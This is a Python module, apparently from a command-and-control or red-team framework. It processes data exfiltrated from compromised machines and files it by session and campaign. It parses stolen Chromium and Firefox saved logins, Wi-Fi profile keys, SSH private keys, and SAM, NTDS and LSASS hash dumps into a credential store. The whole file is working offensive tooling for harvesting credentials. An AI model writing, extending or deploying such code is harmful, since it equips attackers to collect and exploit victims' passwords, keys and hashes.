import json
from backend.database import insert_loot, insert_credential


async def process_exfil(session_id: str, filename: str, data: bytes,
                        campaign_id: str = None):
    parsed = _try_parse(filename, data)
    if not parsed:
        return None

    loot_type, entries = parsed
    loot_id = await insert_loot(
        session_id=session_id, loot_type=loot_type,
        data_json=json.dumps(entries), source_file=filename,
        campaign_id=campaign_id)

    if loot_type in ("chromium_creds", "firefox_creds", "wifi_creds", "credential_dump"):
        for entry in entries:
            await insert_credential(
                loot_id=loot_id,
                username=entry.get("username") or entry.get("user"),
                password_or_hash=entry.get("password") or entry.get("hash") or entry.get("key"),
                domain=entry.get("domain"),
                url=entry.get("url") or entry.get("origin"),
                source=loot_type)

    return loot_id


def _try_parse(filename: str, data: bytes):
    fn = filename.lower()
    try:
        text = data.decode("utf-8", errors="replace")
    except Exception:
        text = ""

    if fn.endswith(".json"):
        return _parse_json_creds(text)
    if "wifi" in fn and fn.endswith(".xml"):
        return _parse_wifi_xml(text)
    if fn.endswith(".pub") or fn.endswith("_rsa") or fn.endswith("_ed25519") or "id_" in fn:
        return ("ssh_key", [{"filename": filename, "content": text[:4096]}])
    if "sam" in fn or "ntds" in fn or "lsass" in fn or "hashdump" in fn:
        return _parse_hash_dump(text)
    return None


def _parse_json_creds(text: str):
    try:
        data = json.loads(text)
    except json.JSONDecodeError:
        return None

    if not isinstance(data, list) or len(data) == 0:
        return None

    sample = data[0] if isinstance(data[0], dict) else {}

    if "origin_url" in sample or "action_url" in sample:
        entries = []
        for item in data:
            if not isinstance(item, dict):
                continue
            entries.append({
                "url": item.get("origin_url") or item.get("action_url", ""),
                "username": item.get("username_value", ""),
                "password": item.get("password_value", ""),
                "domain": _domain_from_url(item.get("origin_url", "")),
            })
        return ("chromium_creds", entries)

    if "hostname" in sample and ("encryptedUsername" in sample or "username" in sample):
        entries = []
        for item in data:
            if not isinstance(item, dict):
                continue
            entries.append({
                "url": item.get("hostname", ""),
                "username": item.get("encryptedUsername") or item.get("username", ""),
                "password": item.get("encryptedPassword") or item.get("password", ""),
                "domain": _domain_from_url(item.get("hostname", "")),
            })
        return ("firefox_creds", entries)

    if "username" in sample or "user" in sample:
        entries = []
        for item in data:
            if not isinstance(item, dict):
                continue
            entries.append({
                "username": item.get("username") or item.get("user", ""),
                "password": item.get("password") or item.get("hash", ""),
                "domain": item.get("domain", ""),
                "url": item.get("url", ""),
            })
        return ("credential_dump", entries)

    return None


def _parse_wifi_xml(text: str):
    import re
    entries = []
    profiles = re.findall(r"<name>(.+?)</name>", text)
    keys = re.findall(r"<keyMaterial>(.+?)</keyMaterial>", text)
    for i, name in enumerate(profiles):
        key = keys[i] if i < len(keys) else ""
        entries.append({"username": name, "key": key, "domain": "wifi"})
    return ("wifi_creds", entries) if entries else None


def _parse_hash_dump(text: str):
    entries = []
    for line in text.strip().splitlines():
        parts = line.split(":")
        if len(parts) >= 2:
            entries.append({
                "username": parts[0],
                "hash": ":".join(parts[1:]),
                "domain": "",
            })
    return ("credential_dump", entries) if entries else None


def _domain_from_url(url: str) -> str:
    try:
        from urllib.parse import urlparse
        return urlparse(url).hostname or ""
    except Exception:
        return ""


